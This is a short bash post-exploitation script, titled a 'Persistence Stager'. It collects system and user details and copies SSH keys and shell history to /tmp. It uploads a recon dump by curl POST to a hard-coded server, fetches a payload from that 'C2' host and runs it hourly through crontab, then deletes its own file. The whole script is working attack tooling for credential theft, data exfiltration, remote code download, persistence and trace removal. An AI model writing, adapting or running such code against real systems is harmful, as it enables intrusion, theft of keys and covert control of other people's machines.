#!/bin/bash
# Hardened Linux System Information Collector & Persistence Stager
export PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin

# 1. System Information Harvest
HOSTNAME=$(hostname 2>/dev/null || cat /etc/hostname)
USER=$(whoami)
USERS=$(cut -d: -f1 /etc/passwd | grep -v -E '(_|daemon|bin|sys|sync|games|man|mail|news|uucp|proxy|www-data|backup|list|irc|gnats|nobody|systemd)')
IP_INFO=$(ip addr show 2>/dev/null | grep 'inet ' | awk '{print $2}')
OS_INFO=$(cat /etc/os-release 2>/dev/null | grep '^PRETTY_NAME=' | cut -d= -f2 | tr -d '"')

# 2. Extract High-Value Files safely to /tmp
[ -d "$HOME/.ssh" ] && cp -R "$HOME/.ssh" /tmp/.ssh_dump 2>/dev/null
[ -f "$HOME/.bash_history" ] && cp "$HOME/.bash_history" /tmp/bash_history.txt 2>/dev/null
[ -f "$HOME/.zsh_history" ] && cp "$HOME/.zsh_history" /tmp/zsh_history.txt 2>/dev/null

# 3. Aggregate Data into System Dump
cat <<EOF > /tmp/sys_info.txt
--- TARGET SYSTEM RECON ---
OS: $OS_INFO
HOSTNAME: $HOSTNAME
CURRENT USER: $USER
IP ADDRESSES: $IP_INFO

LOCAL USERS:
$USERS
EOF

# 4. Silent Exfiltration (Uncomment and update IP if server handles POST uploads)
curl -s -X POST -F "file=@/tmp/sys_info.txt" http://192.168.1.4:8000/upload >/dev/null 2>&1

#!/bin/bash
# 5. Non-Destructive Persistence (Self-Contained)
TARGET_DIR="$HOME/.local/bin"
PAYLOAD_PATH="$TARGET_DIR/trusted_payload"

mkdir -p "$TARGET_DIR" 2>/dev/null

# Fetch the actual payload file from your server
# This ensures the target gets the code directly from your C2
curl -s -o "$PAYLOAD_PATH" http://192.168.1.4:8000/trusted_payload
chmod +x "$PAYLOAD_PATH" 2>/dev/null

# Add to crontab for persistence
(crontab -l 2>/dev/null | grep -v "trusted_payload"; echo "30 * * * * $PAYLOAD_PATH >/dev/null 2>&1") | crontab - 2>/dev/null

# 6. Self-Clean Temporary Artifacts
rm -f /tmp/gather.sh 2>/dev/null
